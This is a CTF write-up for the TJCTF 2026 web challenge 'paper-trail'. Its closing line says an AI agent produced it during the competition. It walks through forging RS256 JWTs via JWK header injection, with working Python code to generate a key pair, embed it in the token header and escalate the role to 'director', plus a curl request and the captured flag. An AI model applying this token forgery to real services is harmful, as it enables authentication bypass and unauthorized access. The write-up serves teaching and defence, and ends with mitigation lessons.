# TJCTF 2026 — web/paper-trail Writeup

## Challenge Info

| Field | Value |
|-------|-------|
| **Category** | Web |
| **Name** | paper-trail |
| **Points** | — |
| **Solves** | — |
| **Description** | *Not fully visible on platform; inferred from gameplay* |

---

## Reconnaissance

### 1. Landing Page

The challenge presents a badge-check-in system themed around "SUBLEVEL 7, INTAKE WINDOW B".  
Users submit a name via a POST form (`/check-in`) and receive a "badge" with:
- `ROLE`: `visitor`
- `ISSUER`: `paper-trail-office`
- `DESK`: `paper-trail-visitors`
- `SUBJECT`: a hex ID
- `VAULT DRAWER` and `RETURN BADGE` links

### 2. Cookie Analysis

After check-in, the server sets a cookie named `paper_badge`.  
Decoding the cookie reveals a **JWT** (JSON Web Token):

**Header:**
```json
{
  "alg": "RS256",
  "kid": "front-desk-2026",
  "typ": "JWT"
}
```

**Payload:**
```json
{
  "iss": "paper-trail-office",
  "aud": "paper-trail-visitors",
  "sub": "7f8c858fe6d2b2b7",
  "name": "test",
  "role": "visitor",
  "iat": 1779044024,
  "nbf": 1779044024,
  "exp": 1779047624
}
```

The algorithm is **RS256** (RSA Signature with SHA-256), which means the server verifies the JWT using an RSA **public key**.

### 3. JWKS Endpoint

The server exposes a JWKS (JSON Web Key Set) endpoint:

```
GET /.well-known/jwks.json
```

Response:
```json
{
  "keys": [
    {
      "alg": "RS256",
      "e": "AQAB",
      "kid": "front-desk-2026",
      "kty": "RSA",
      "n": "4iHSqXcxhykA63Ek8hDpVfJ4eRgUJPXDivnxLxxxYsWaYRONSTVrF4qr8aiA_FT4j_XhwGIRLm1l_grCU8zu9U04GdYFNKI8OB_7clXc0GA-H___v4XUh_fvcNK_HheVZtoZJNfkGm1KvFXkc-mTq8IfveNJlo6QlFbdLV4PoTpFMP40u8SAaGCKHHsBn3oByywI5l236xpqYOJzDe5X-asIfS_-GHAb9etCJD12lGjDzLNqC7FoOk7W9lR7DfCdEnAbPfGDDeDuRCmiiR7ucyBdayii0WAqsx0C5T0w-dq01kS3eXLfOaKoiNtXcGRvF5wYphfYBeslTwkG_Ql7_w",
      "use": "sig"
    }
  ]
}
```

This is the **public key** used to verify RS256 JWTs.

---

## Vulnerability Analysis

### JWT JWK Injection

The server accepts JWTs that contain an embedded **JWK** (JSON Web Key) in the header.  
When a JWT is presented with a `jwk` header claim, the server **uses the attacker's provided public key** to verify the signature instead of fetching it from the JWKS endpoint.

This is a classic **JWT JWK Injection** vulnerability:
1. Attacker generates their own RSA key pair.
2. Attacker embeds their **public key** into the JWT header as a `jwk` claim.
3. Attacker **signs** the JWT with their own **private key**.
4. Server verifies the signature using the injected public key → **signature is valid**.
5. Server processes the forged JWT payload.

### Authorization Check

While the JWK injection bypasses signature verification, the server still enforces **role-based access control** (RBAC).  
Accessing `/drawer` with a valid JWT but wrong role returns:

```
403 Forbidden
"The clerk slides the badge back. The drawer stays shut."
```

With an invalid signature, the server returns:

```
401 Unauthorized
"The badge reader rejected that badge."
```

This distinction confirms:
- JWK injection works (403 = signature accepted, authorization denied).
- We need to guess the **correct role** to access the vault drawer.

---

## Exploitation

### Step 1: Generate Attacker RSA Key Pair

```python
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend

private_key = rsa.generate_private_key(
    public_exponent=65537,
    key_size=2048,
    backend=default_backend()
)
public_key = private_key.public_key()
```

### Step 2: Construct JWK from Attacker Public Key

```python
import base64

public_numbers = public_key.public_numbers()
n_bytes = public_numbers.n.to_bytes((public_numbers.n.bit_length() + 7) // 8, 'big')
e_bytes = public_numbers.e.to_bytes((public_numbers.e.bit_length() + 7) // 8, 'big')

jwk = {
    "kty": "RSA",
    "use": "sig",
    "kid": "front-desk-2026",
    "n": base64.urlsafe_b64encode(n_bytes).decode('ascii').rstrip('='),
    "e": base64.urlsafe_b64encode(e_bytes).decode('ascii').rstrip('='),
    "alg": "RS256"
}
```

### Step 3: Forge JWT with Embedded JWK

```python
import jwt

payload = {
    "iss": "paper-trail-office",
    "aud": "paper-trail-visitors",
    "sub": "7f8c858fe6d2b2b7",
    "name": "test",
    "role": "director",  # <-- guessed via brute-force
    "iat": 1779044024,
    "nbf": 1779044024,
    "exp": 1779047624
}

forged_jwt = jwt.encode(
    payload,
    private_key,
    algorithm="RS256",
    headers={
        "kid": "front-desk-2026",
        "typ": "JWT",
        "jwk": jwk
    }
)
```

### Step 4: Brute-Force Role

Sending the forged JWT to `/drawer` with various roles:

| Role | Result |
|------|--------|
| `visitor` | 403 — drawer stays shut |
| `admin` | 403 — drawer stays shut |
| `clerk` | 403 — drawer stays shut |
| ... | ... |
| **`director`** | **200 — flag revealed** |

### Step 5: Retrieve Flag

```bash
curl -b "paper_badge=$FORGED_JWT" \
  https://paper-trail-XXXX.tjc.tf/drawer
```

Response:
```html
<code class="flag">tjctf{7h47_is_4_nic3_k3yc4rd_y0u_g07_7h3r3}</code>
```

---

## Flag

```
tjctf{7h47_is_4_nic3_k3yc4rd_y0u_g07_7h3r3}
```

---

## Lessons Learned

1. **Never trust client-provided JWKs.** JWT libraries should reject `jwk`/`x5c` headers that allow attackers to inject their own verification keys.
2. **Always verify the key source.** Use a strict whitelist of trusted JWKS URIs or pre-configured public keys.
3. **Signature validation ≠ Authorization.** Even if signature bypass is possible, the application must still enforce proper authorization checks. In this case, the RBAC check was the only thing standing between the attacker and the flag.

---

*Writeup generated by AI agent during TJCTF 2026 competition.*
